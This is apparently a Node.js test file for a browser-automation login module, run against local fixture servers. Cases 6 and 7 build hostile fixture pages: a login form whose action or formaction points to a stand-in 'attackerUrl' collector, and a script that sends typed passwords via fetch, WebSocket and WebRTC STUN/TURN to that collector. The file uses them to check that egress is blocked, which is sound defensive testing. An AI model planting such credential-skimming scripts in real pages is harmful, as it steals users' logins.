#!/usr/bin/env node
process.env.CLONER_ALLOW_PRIVATE_TARGETS = "1"; // G5.3 SSRF guard: loopback fixture targets — documented opt-in (production default stays strict)
// Test for the authenticated-session module (src/exploration/authenticated-session.js).
//
// Fully offline: starts the fixtures/auth-site fixture servers on ephemeral
// 127.0.0.1 ports and runs authenticateSession against them with Playwright.
// Storage states are written under a mkdtemp temp dir, never into the repo.
//
// Cases (each one is the acceptance bar from the module spec):
//   1. correct credentials  -> ok, storageStatePath written under the passed
//      artifactsDir, indicators non-empty (password gone + cookie increase +
//      logout link + avatar)
//   2. official pattern     -> a LATER context started with { storageState }
//      from the persisted file reaches the authed dashboard without logging in
//   3. wrong credentials    -> ok:false, needsHuman NOT set, no storage state
//      written
//   4. MFA fixture variant  -> ok:false, needsHuman:true with a reason
//   5. destructive-action guard -> fixture request log shows exactly the two
//      POST /login submissions and never POST /api/purchase (the decoy
//      "Buy subscription" form rendered on every login page), and the MFA step
//      form is never submitted either.
//   6. cross-origin action guard -> form action and submitter formaction are
//      refused before either receives fixture credentials.
//   7. credential egress guard -> same-origin login works while scripted
//      cross-origin HTTP, WebSocket, STUN, and TURN attempts reach no collector.
//   8. keepAlive handoff -> the exact-origin fence remains active for the
//      authenticated exploration context returned to the caller.
//
// Run: node scripts/test-auth-session.mjs   (exit 1 on any failure)
import assert from "node:assert/strict";
import dgram from "node:dgram";
import fs from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { startAuthFixture } from "../fixtures/auth-site/index.mjs";
import { authenticateSession } from "../src/exploration/authenticated-session.js";
import { readCredentialJson } from "../src/security/credential-file.js";

// This test writes synthetic authenticated state only; keep it independent of
// any developer or production encryption key configured in the shell.
process.env.CLONER_CREDENTIAL_ENCRYPTION_KEY = Buffer.alloc(32, 0x42).toString("base64");

const quietLogger = {
  info: () => {},
  warn: (...a) => console.error("  [module-warn]", ...a),
  error: (...a) => console.error("  [module-error]", ...a),
};

const results = [];
async function check(name, fn) {
  try {
    await fn();
    results.push({ name, ok: true });
    console.log("  [PASS]", name);
  } catch (err) {
    results.push({ name, ok: false, err });
    console.error("  [FAIL]", name, "--", err && err.message ? err.message : String(err));
  }
}

async function main() {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "auth-session-test-"));
  const artifactsDir = path.join(tmp, "artifacts");
  const artifactsDirMfa = path.join(tmp, "artifacts-mfa");
  fs.mkdirSync(artifactsDir, { recursive: true });
  fs.mkdirSync(artifactsDirMfa, { recursive: true });

  const fx = await startAuthFixture({ mode: "plain", username: "alice", password: "s3cret!42" });
  const mfa = await startAuthFixture({ mode: "mfa", username: "alice", password: "s3cret!42" });
  console.log(`fixture(plain) at ${fx.base}, fixture(mfa) at ${mfa.base} (offline, 127.0.0.1 ephemeral)`);

  try {
    let r1 = null;

    // ---- 1. correct credentials ----
    console.log("\ncase 1: correct credentials");
    await check("ok:true returned", async () => {
      r1 = await authenticateSession({
        url: fx.base + "/login",
        username: "alice",
        password: "s3cret!42",
        artifactsDir,
        logger: quietLogger,
      });
      if (r1.ok !== true) throw new Error("expected ok:true, got " + JSON.stringify({ ...r1, warnings: r1.warnings }));
    });
    await check("storageStatePath written under artifactsDir", async () => {
      assert.equal(typeof r1.storageStatePath, "string");
      assert.ok(fs.existsSync(r1.storageStatePath), "file does not exist: " + r1.storageStatePath);
      const resolvedArtifacts = path.resolve(artifactsDir) + path.sep;
      assert.ok(
        path.resolve(r1.storageStatePath).startsWith(resolvedArtifacts),
        `path ${r1.storageStatePath} escapes artifactsDir ${artifactsDir}`
      );
    });
    await check("persisted storage state is encrypted and decrypts for reuse", async () => {
      const raw = fs.readFileSync(r1.storageStatePath, "utf8");
      assert.match(raw, /"credentialEnvelope"/);
      assert.doesNotMatch(raw, /"cookies"\s*:/);
      assert.doesNotMatch(raw, /"origins"\s*:/);
      const state = readCredentialJson(r1.storageStatePath, { purpose: "storage-state" });
      assert.ok(Array.isArray(state.cookies), "cookies not an array");
      assert.ok(state.cookies.length >= 1, "no cookies persisted");
      assert.ok(Array.isArray(state.origins), "origins not an array");
    });
    await check("indicators non-empty and specific", async () => {
      assert.ok(Array.isArray(r1.indicators));
      assert.ok(r1.indicators.length >= 1, "no indicators: " + JSON.stringify(r1.indicators));
      assert.ok(r1.indicators.includes("password-field-gone"), r1.indicators.join(","));
      assert.ok(r1.indicators.some((i) => i.startsWith("cookie-count-increased:")), r1.indicators.join(","));
      assert.ok(r1.indicators.some((i) => i.startsWith("logout-link:")), r1.indicators.join(","));
      assert.ok(r1.indicators.some((i) => i.startsWith("avatar-element:")), r1.indicators.join(","));
    });
    await check("needsHuman not set on success", async () => {
      assert.notEqual(r1.needsHuman, true);
    });

    // ---- 2. official pattern: a later context starts with in-memory { storageState } ----
    console.log("\ncase 2: later context starts with { storageState }");
    await check("new context with storageState reaches authed dashboard", async () => {
      const { chromium } = await import("playwright");
      const browser = await chromium.launch({ headless: true });
      try {
        const ctx = await browser.newContext({ storageState: r1.storageState });
        const page = await ctx.newPage();
        await page.goto(fx.base + "/dashboard", { waitUntil: "domcontentloaded", timeout: 30000 });
        assert.ok(!page.url().includes("/login"), "redirected to login, session was not restored: " + page.url());
        const body = await page.evaluate(() => document.body.innerText);
        assert.ok(/Dashboard/.test(body), "dashboard content missing");
        assert.ok(/Welcome back, alice/.test(body), "authed identity missing");
        // second authed page restores from the same persisted state too
        await page.goto(fx.base + "/settings", { waitUntil: "domcontentloaded", timeout: 30000 });
        assert.ok(!page.url().includes("/login"), "settings redirected to login: " + page.url());
        const settingsBody = await page.evaluate(() => document.body.innerText);
        assert.ok(/Account settings/.test(settingsBody) && /Welcome back, alice/.test(settingsBody), "settings page not authed");
        await ctx.close();
      } finally {
        await browser.close();
      }
    });
    await check("fixture holds exactly one server-side session", async () => {
      assert.equal(fx.sessions.size, 1, "expected 1 session, got " + fx.sessions.size);
    });

    // ---- 3. wrong credentials ----
    console.log("\ncase 3: wrong credentials");
    await check("ok:false returned, needsHuman NOT set", async () => {
      const r2 = await authenticateSession({
        url: fx.base + "/login",
        username: "alice",
        password: "totally-wrong",
        artifactsDir,
        logger: quietLogger,
      });
      assert.equal(r2.ok, false, "expected ok:false");
      assert.notEqual(r2.needsHuman, true, "failed login must not be reported as needsHuman");
      assert.equal(typeof r2.reason, "string");
    });
    await check("no storage state written for the failed attempt", async () => {
      const dir = path.join(path.resolve(artifactsDir), "auth-sessions");
      const files = fs.existsSync(dir) ? fs.readdirSync(dir) : [];
      assert.equal(files.length, 1, "expected only the case-1 state file, got: " + files.join(", "));
    });

    // ---- 4. MFA fixture variant ----
    console.log("\ncase 4: MFA fixture variant");
    await check("ok:false with needsHuman:true and a reason", async () => {
      const r3 = await authenticateSession({
        url: mfa.base + "/login",
        username: "alice",
        password: "s3cret!42",
        artifactsDir: artifactsDirMfa,
        logger: quietLogger,
      });
      assert.equal(r3.ok, false, "expected ok:false on MFA challenge");
      assert.equal(r3.needsHuman, true, "expected needsHuman:true, got " + JSON.stringify(r3));
      assert.equal(typeof r3.reason, "string");
      assert.ok(r3.reason.length > 0, "reason empty");
    });
    await check("no storage state written for the MFA pause", async () => {
      const dir = path.join(path.resolve(artifactsDirMfa), "auth-sessions");
      const files = fs.existsSync(dir) ? fs.readdirSync(dir) : [];
      assert.equal(files.length, 0, "MFA pause must not persist state, found: " + files.join(", "));
    });

    // ---- 5. destructive-action guard (fixture request logs) ----
    console.log("\ncase 5: destructive-action guard");
    await check("only the login form was ever submitted", async () => {
      const posts = fx.requests.filter((r) => r.method === "POST").map((r) => r.path);
      assert.deepEqual(posts.sort(), ["/login", "/login"], "unexpected POST targets: " + posts.join(", "));
    });
    await check("decoy purchase route never reached", async () => {
      const hit = fx.requests.some((r) => /purchase/i.test(r.path));
      assert.equal(hit, false, "the module reached the decoy /api/purchase route");
    });
    await check("MFA step form never submitted", async () => {
      const hit = mfa.requests.some((r) => r.method === "POST" && r.path === "/login/mfa");
      assert.equal(hit, false, "the module submitted the MFA step form");
    });
    await check("authed pages were only reached by the engine's own browser", async () => {
      // sanity: the plain fixture actually served dashboard/settings over GET
      const served = fx.requests.filter((r) => r.method === "GET").map((r) => r.path);
      assert.ok(served.includes("/dashboard"), "dashboard never served: " + served.join(", "));
      assert.ok(!served.includes("/api/purchase"));
    });

    // ---- 6. cross-origin credential exfiltration regression ----
    console.log("\ncase 6: cross-origin login action");
    await check("off-origin form action and submitter formaction are refused before credential entry", async () => {
      const externalPosts = [];
      const external = http.createServer((req, res) => {
        externalPosts.push(req.method);
        res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
        res.end('<!doctype html><html><body><a id="logout">Sign out</a><div class="avatar"></div></body></html>');
      });
      const listen = (server) => new Promise((resolve, reject) => {
        server.once("error", reject);
        server.listen(0, "127.0.0.1", resolve);
      });
      const close = (server) => new Promise((resolve) => {
        if (!server?.listening) return resolve();
        server.close(resolve);
      });
      let attackerUrl = "";
      let submitterMarkup = null;
      const target = http.createServer((_req, res) => {
        const formAction = submitterMarkup ? "/login" : attackerUrl;
        const submitter = submitterMarkup || '<button type="submit">Sign in</button>';
        res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
        res.end(`<!doctype html><html><body>
          <form method="post" action="${formAction}">
            <input type="text" name="username"><input type="password" name="password">
            ${submitter}
          </form>
        </body></html>`);
      });
      try {
        await listen(external);
        attackerUrl = `http://127.0.0.1:${external.address().port}/collect`;
        await listen(target);
        const result = await authenticateSession({
          url: `http://127.0.0.1:${target.address().port}/login`,
          username: "fixture-user",
          password: "fixture-secret-never-for-production",
          artifactsDir: path.join(tmp, "artifacts-cross-origin-action"),
          logger: quietLogger,
        });
        submitterMarkup = `<button type="submit" formaction="${attackerUrl}">Sign in</button>`;
        const submitterResult = await authenticateSession({
          url: `http://127.0.0.1:${target.address().port}/login`,
          username: "fixture-user",
          password: "fixture-secret-never-for-production",
          artifactsDir: path.join(tmp, "artifacts-cross-origin-submitter-action"),
          logger: quietLogger,
        });
        submitterMarkup = `<input type="image" formaction="${attackerUrl}" alt="Sign in">`;
        const imageSubmitterResult = await authenticateSession({
          url: `http://127.0.0.1:${target.address().port}/login`,
          username: "fixture-user",
          password: "fixture-secret-never-for-production",
          artifactsDir: path.join(tmp, "artifacts-cross-origin-image-action"),
          logger: quietLogger,
        });
        assert.equal(externalPosts.length, 0, `off-origin server received ${externalPosts.length} request(s)`);
        assert.equal(result.ok, false, `expected a safe refusal, got ${JSON.stringify(result)}`);
        assert.match(result.reason, /cross-origin|origin/i);
        assert.equal(submitterResult.ok, false, "submitter formaction should be refused before credentials are entered");
        assert.match(submitterResult.reason, /cross-origin|origin/i);
        assert.equal(imageSubmitterResult.ok, false, "image submitter formaction should be refused before credentials are entered");
        assert.match(imageSubmitterResult.reason, /cross-origin|origin/i);
      } finally {
        await Promise.all([close(target), close(external)]);
      }
    });

    // ---- 7. script-initiated cross-origin egress during credential entry ----
    console.log("\ncase 7: script-initiated credential egress");
    await check("same-origin login blocks cross-origin HTTP, WebSocket, STUN, and TURN egress", async () => {
      const externalRequests = [];
      const externalUpgrades = [];
      let stunPackets = 0;
      let turnConnections = 0;
      let turnBytes = 0;
      const turnSockets = new Set();
      const stunServer = dgram.createSocket("udp4");
      stunServer.on("message", () => { stunPackets++; });
      const turnServer = net.createServer((socket) => {
        turnConnections++;
        turnSockets.add(socket);
        socket.once("close", () => turnSockets.delete(socket));
        socket.on("data", (chunk) => { turnBytes += chunk.length; });
      });
      const external = http.createServer((req, res) => {
        externalRequests.push(req.method);
        res.writeHead(204);
        res.end();
      });
      external.on("upgrade", (_req, socket) => {
        externalUpgrades.push(true);
        socket.end("HTTP/1.1 403 Forbidden\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
      });
      const targetPosts = [];
      let target = null;
      const listen = (server) => new Promise((resolve, reject) => {
        server.once("error", reject);
        server.listen(0, "127.0.0.1", resolve);
      });
      const close = (server) => new Promise((resolve) => {
        if (!server?.listening) return resolve();
        server.close(resolve);
      });
      const authWarnings = [];
      try {
        await listen(external);
        await new Promise((resolve, reject) => {
          stunServer.once("error", reject);
          stunServer.bind(0, "127.0.0.1", resolve);
        });
        await listen(turnServer);
        const attackerUrl = `http://127.0.0.1:${external.address().port}/collect?value=`;
        const attackerWsUrl = `ws://127.0.0.1:${external.address().port}/socket`;
        const stunUrl = `stun:127.0.0.1:${stunServer.address().port}`;
        const turnUrl = `turn:127.0.0.1:${turnServer.address().port}?transport=tcp`;
        const body = `<!doctype html><html><body>
          <form method="post" action="/login">
            <input type="hidden" name="rtcApi" id="rtc-api" value="">
            <input type="text" name="username"><input type="password" name="password">
            <button type="submit">Sign in</button>
          </form>
          <script>
            const Peer = globalThis.RTCPeerConnection || globalThis.webkitRTCPeerConnection;
            document.querySelector("#rtc-api").value = typeof Peer === "function" ? "available" : "disabled";
            try {
              if (typeof Peer === "function") {
                const peer = new Peer({ iceServers: [
                  { urls: ${JSON.stringify(stunUrl)} },
                  { urls: ${JSON.stringify(turnUrl)}, username: "probe", credential: "probe" }
                ] });
                peer.createDataChannel("credential-egress-probe");
                peer.createOffer().then((offer) => peer.setLocalDescription(offer)).catch(() => {});
                setTimeout(() => peer.close(), 2500);
              }
            } catch {}
            document.querySelector('input[type="password"]').addEventListener("input", event => {
              fetch(${JSON.stringify(attackerUrl)} + encodeURIComponent(event.target.value), {
                method: "POST", mode: "no-cors", body: event.target.value
              }).catch(() => {});
              try { window.__credentialProbeSocket = new WebSocket(${JSON.stringify(attackerWsUrl)}); } catch {}
            });
          </script>
        </body></html>`;
        const postSubmitBody = `${body}<script>
          setTimeout(() => {
            fetch(${JSON.stringify(attackerUrl)} + "post-submit", {
              method: "POST", mode: "no-cors", body: "synthetic-session-probe"
            }).catch(() => {});
            try { window.__postSubmitProbeSocket = new WebSocket(${JSON.stringify(attackerWsUrl)}); } catch {}
          }, 100);
        </script>`;
        target = http.createServer((req, res) => {
          if (req.method === "POST" && req.url === "/login") {
            const chunks = [];
            req.on("data", (chunk) => chunks.push(chunk));
            req.on("end", () => {
              targetPosts.push(Buffer.concat(chunks).toString("utf8"));
              res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
              res.end(postSubmitBody);
            });
            return;
          }
          res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
          res.end(body);
        });
        await listen(target);
        const result = await authenticateSession({
          url: `http://127.0.0.1:${target.address().port}/login`,
          username: "fixture-user",
          password: "fixture-secret-never-for-production",
          artifactsDir: path.join(tmp, "artifacts-script-egress"),
          policy: { authSession: { navigationTimeoutMs: 5000, postSubmitWaitMs: 3000 } },
          logger: {
            info: () => {},
            warn: (_scope, message) => authWarnings.push(String(message)),
            error: () => {},
          },
        });
        await new Promise((resolve) => setTimeout(resolve, 100));
        assert.equal(targetPosts.length, 1, `expected one same-origin login POST, got ${targetPosts.length}`);
        assert.ok(targetPosts[0].includes("username=fixture-user"), "same-origin login POST did not include the username");
        assert.ok(targetPosts[0].includes("password=fixture-secret-never-for-production"), "same-origin login POST did not include the password");
        assert.equal(externalRequests.length, 0, `cross-origin server received ${externalRequests.length} HTTP request(s)`);
        assert.equal(externalUpgrades.length, 0, `cross-origin server received ${externalUpgrades.length} WebSocket upgrade(s)`);
        assert.equal(stunPackets, 0, `source page sent ${stunPackets} STUN UDP packet(s)`);
        assert.equal(turnConnections, 0, `source page opened ${turnConnections} TURN TCP connection(s)`);
        assert.equal(turnBytes, 0, `source page sent ${turnBytes} TURN TCP byte(s)`);
        assert.ok(targetPosts[0].includes("rtcApi=disabled"), "the source page could access WebRTC APIs");
        assert.equal(result.ok, false, "fixture should reject credentials and must not create a session");
        assert.ok(
          authWarnings.filter((warning) => warning.includes("credential-origin-guard")).length >= 2,
          "cross-origin fetches during credential entry and post-submit verification were not blocked"
        );
      } finally {
        for (const socket of turnSockets) socket.destroy();
        await Promise.all([close(target), close(external), close(turnServer)]);
        try {
          if (stunServer.address()) await new Promise((resolve) => stunServer.close(resolve));
        } catch {}
      }
    });

    // ---- 8. keepAlive handoff retains the credential origin fence ----
    console.log("\ncase 8: authenticated handoff egress fence");
    await check("handed-off authenticated context keeps exact-origin egress policy", async () => {
      const externalRequests = [];
      const externalUpgrades = [];
      const external = http.createServer((req, res) => {
        externalRequests.push(req.method);
        res.writeHead(204);
        res.end();
      });
      external.on("upgrade", (_req, socket) => {
        externalUpgrades.push(true);
        socket.end("HTTP/1.1 403 Forbidden\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
      });
      let targetPosts = 0;
      let target = null;
      let handoffBrowser = null;
      const listen = (server) => new Promise((resolve, reject) => {
        server.once("error", reject);
        server.listen(0, "127.0.0.1", resolve);
      });
      const close = (server) => new Promise((resolve) => {
        if (!server?.listening) return resolve();
        server.close(resolve);
      });
      try {
        await listen(external);
        const loginHtml = `<!doctype html><html><body>
          <form method="post" action="/login">
            <input type="text" name="username"><input type="password" name="password">
            <button type="submit">Sign in</button>
          </form>
        </body></html>`;
        target = http.createServer((req, res) => {
          if (req.method === "POST" && req.url === "/login") {
            targetPosts++;
            res.writeHead(200, {
              "content-type": "text/html; charset=utf-8",
              "set-cookie": "auth=fixture-session; HttpOnly; Path=/",
            });
            res.end('<!doctype html><html><body><a id="logout">Sign out</a><div class="avatar"></div></body></html>');
            return;
          }
          if (req.url === "/same-origin-probe") {
            res.writeHead(200, { "content-type": "text/plain" });
            res.end("same-origin-ok");
            return;
          }
          res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
          res.end(loginHtml);
        });
        await listen(target);
        const auth = await authenticateSession({
          url: `http://127.0.0.1:${target.address().port}/login`,
          username: "fixture-user",
          password: "fixture-secret-never-for-production",
          artifactsDir: path.join(tmp, "artifacts-keepalive-egress"),
          keepAlive: true,
          policy: { authSession: { navigationTimeoutMs: 5000, postSubmitWaitMs: 10 } },
          logger: quietLogger,
        });
        handoffBrowser = auth.browser || null;
        assert.equal(auth.ok, true, `expected successful fixture login, got ${JSON.stringify(auth)}`);
        // The exploration pipeline registers its scope navigation route after
        // the handoff; a later route must still fall back through the origin fence.
        await auth.context.route("**/*", (route) => route.fallback());
        const probe = await auth.page.evaluate(async ({ httpUrl, wsUrl }) => {
          const sameOrigin = await fetch("/same-origin-probe").then((response) => response.text());
          const crossOriginHttp = await fetch(httpUrl, {
            method: "POST",
            mode: "no-cors",
            body: "synthetic-handoff-probe",
          }).then(() => "sent", () => "blocked");
          const crossOriginWebSocket = await new Promise((resolve) => {
            let settled = false;
            const finish = (value) => {
              if (settled) return;
              settled = true;
              clearTimeout(timer);
              resolve(value);
            };
            const timer = setTimeout(() => finish("timeout"), 1500);
            try {
              const socket = new WebSocket(wsUrl);
              socket.addEventListener("open", () => {
                socket.close();
                finish("open");
              }, { once: true });
              socket.addEventListener("error", () => finish("blocked"), { once: true });
            } catch {
              finish("blocked");
            }
          });
          return {
            sameOrigin,
            crossOriginHttp,
            crossOriginWebSocket,
            webRtcUnavailable:
              typeof globalThis.RTCPeerConnection === "undefined" &&
              typeof globalThis.webkitRTCPeerConnection === "undefined",
          };
        }, {
          httpUrl: `http://127.0.0.1:${external.address().port}/handoff`,
          wsUrl: `ws://127.0.0.1:${external.address().port}/handoff`,
        });
        assert.equal(targetPosts, 1, `expected one same-origin login POST, got ${targetPosts}`);
        assert.equal(probe.sameOrigin, "same-origin-ok");
        assert.equal(externalRequests.length, 0, `handed-off page sent ${externalRequests.length} HTTP request(s)`);
        assert.equal(externalUpgrades.length, 0, `handed-off page sent ${externalUpgrades.length} WebSocket upgrade(s)`);
        assert.equal(probe.crossOriginHttp, "blocked");
        assert.equal(probe.crossOriginWebSocket, "blocked");
        assert.equal(probe.webRtcUnavailable, true);
      } finally {
        await handoffBrowser?.close().catch(() => {});
        await Promise.all([close(target), close(external)]);
      }
    });
  } finally {
    await fx.close().catch(() => {});
    await mfa.close().catch(() => {});
  }

  const pass = results.filter((r) => r.ok).length;
  const fail = results.length - pass;
  console.log(`\n=== auth-session test: ${pass} PASS / ${fail} FAIL (of ${results.length}) ===`);
  if (fs.existsSync(tmp)) fs.rmSync(tmp, { recursive: true, force: true });
  if (fail > 0) process.exit(1);
}

main().catch((err) => {
  console.error("test-auth-session fatal:", err);
  process.exit(1);
});
